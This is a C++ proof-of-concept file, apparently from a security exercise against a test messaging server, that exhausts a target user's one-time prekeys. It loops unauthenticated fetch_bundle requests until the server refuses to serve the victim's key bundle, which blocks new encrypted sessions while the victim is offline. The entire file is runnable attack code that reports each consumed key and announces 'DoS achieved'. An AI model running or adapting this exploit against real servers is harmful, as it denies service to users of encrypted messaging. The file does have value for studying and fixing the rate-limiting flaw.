// attack1.cpp - Prekey Pogo Attack (one-time-prekey exhaustion DoS)
//
// Root cause (observed live): the server hands out - and CONSUMES - one of the
// target's one-time prekeys (OPKs) on every `fetch_bundle`, and `fetch_bundle`
// is completely unauthenticated and un-rate-limited. Any client (we never even
// `register`) can drain a victim's whole OPK inventory in a tight loop. Once
// empty, the server does not just return an empty OPK: it REFUSES fetch_bundle
// outright ("no one-time prekeys available for <user>"), so no honest party can
// start a NEW session with the victim until the victim comes online and
// republishes. The victim being offline is exactly the attack window.
//
// This PoC: open N connections, each sending fetch_bundle for the target, and
// report the `count` field dropping to 0 and then the error. No crypto needed.
//
// Build:  g++ -O2 -std=c++17 -o attack1 attack1.cpp
// Run:    ./attack1 [server_host] [server_port] [target_user] [max_requests]
// e.g.    ./attack1 127.0.0.1 9000 bob 50
//
// Style: raw sockets, no exceptions, no smart pointers; fatal errors ->
// perror/fprintf + exit. One tiny hand-rolled JSON reader (the wire is
// one-line JSON, documented in protocol.md).

#include <arpa/inet.h>
#include <netdb.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>

// ---- tiny helpers ---------------------------------------------------------

// Connect a TCP socket to host:port. Exits on fatal error. Returns fd.
static int dial(const char *host, const char *port) {
    struct addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    struct addrinfo *res = nullptr;
    int e = getaddrinfo(host, port, &hints, &res);
    if (e != 0) {
        fprintf(stderr, "getaddrinfo(%s:%s): %s\n", host, port, gai_strerror(e));
        exit(1);
    }
    int fd = -1;
    for (struct addrinfo *p = res; p; p = p->ai_next) {
        fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, p->ai_addr, p->ai_addrlen) == 0) break;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    if (fd < 0) {
        fprintf(stderr, "could not connect to %s:%s\n", host, port);
        exit(1);
    }
    return fd;
}

// Send a full buffer. Exits on error.
static void send_all(int fd, const std::string &s) {
    size_t off = 0;
    while (off < s.size()) {
        ssize_t n = send(fd, s.data() + off, s.size() - off, 0);
        if (n <= 0) {
            perror("send");
            exit(1);
        }
        off += (size_t)n;
    }
}

// Read one newline-terminated line (the whole response frame).
static std::string recv_line(int fd) {
    std::string out;
    char c;
    for (;;) {
        ssize_t n = recv(fd, &c, 1, 0);
        if (n <= 0) break;  // peer closed / error -> return what we have
        if (c == '\n') break;
        out.push_back(c);
    }
    return out;
}

// Pull the value of a top-level scalar JSON field. Returns "" if absent.
// Good enough for flat server responses (type/count/err/opk_id...).
static std::string json_field(const std::string &j, const std::string &key) {
    std::string pat = "\"" + key + "\"";
    size_t p = j.find(pat);
    if (p == std::string::npos) return "";
    p = j.find(':', p + pat.size());
    if (p == std::string::npos) return "";
    p++;
    while (p < j.size() && (j[p] == ' ' || j[p] == '\t')) p++;
    if (p >= j.size()) return "";
    if (j[p] == '"') {  // string value
        p++;
        std::string v;
        while (p < j.size() && j[p] != '"') {
            if (j[p] == '\\' && p + 1 < j.size()) p++;
            v.push_back(j[p++]);
        }
        return v;
    }
    // number / bool / literal: read until delimiter
    std::string v;
    while (p < j.size() && j[p] != ',' && j[p] != '}' && j[p] != ' ') v.push_back(j[p++]);
    return v;
}

// ---- attack ---------------------------------------------------------------

int main(int argc, char **argv) {
    const char *host = argc > 1 ? argv[1] : "127.0.0.1";
    const char *port = argc > 2 ? argv[2] : "9000";
    std::string target = argc > 3 ? argv[3] : "bob";
    int maxreq = argc > 4 ? atoi(argv[4]) : 50;

    fprintf(stderr, "[*] Prekey Pogo: draining OPKs of '%s' at %s:%s\n",
            target.c_str(), host, port);

    std::string req = "{\"type\":\"fetch_bundle\",\"user\":\"" + target + "\"}\n";
    int consumed = 0;
    bool exhausted = false;

    for (int i = 0; i < maxreq; i++) {
        // Fresh connection each time: the server treats fetch_bundle as a
        // one-shot, unauthenticated request; we never register a username.
        int fd = dial(host, port);
        send_all(fd, req);
        std::string resp = recv_line(fd);
        close(fd);

        std::string type = json_field(resp, "type");
        if (type == "bundle") {
            std::string count = json_field(resp, "count");
            std::string opk_id = json_field(resp, "opk_id");
            consumed++;
            fprintf(stderr, "    fetch #%-3d -> OPK id=%-3s consumed; remaining count=%s\n",
                    i, opk_id.empty() ? "?" : opk_id.c_str(),
                    count.empty() ? "0" : count.c_str());
        } else {  // "err"
            std::string err = json_field(resp, "err");
            fprintf(stderr, "    fetch #%-3d -> DENIED: %s\n", i, err.c_str());
            exhausted = true;
            break;
        }
    }

    fprintf(stderr, "\n[+] Result: consumed %d one-time prekey(s).\n", consumed);
    if (exhausted) {
        fprintf(stderr, "[+] Inventory EXHAUSTED: server now refuses fetch_bundle for "
                        "'%s'.\n", target.c_str());
        fprintf(stderr, "[+] DoS achieved: while '%s' is offline, no honest client can "
                        "establish a NEW session (X3DH needs a bundle the server will "
                        "no longer serve).\n", target.c_str());
    } else {
        fprintf(stderr, "[!] Stopped after %d requests without exhaustion "
                        "(raise max_requests).\n", maxreq);
    }
    return 0;
}
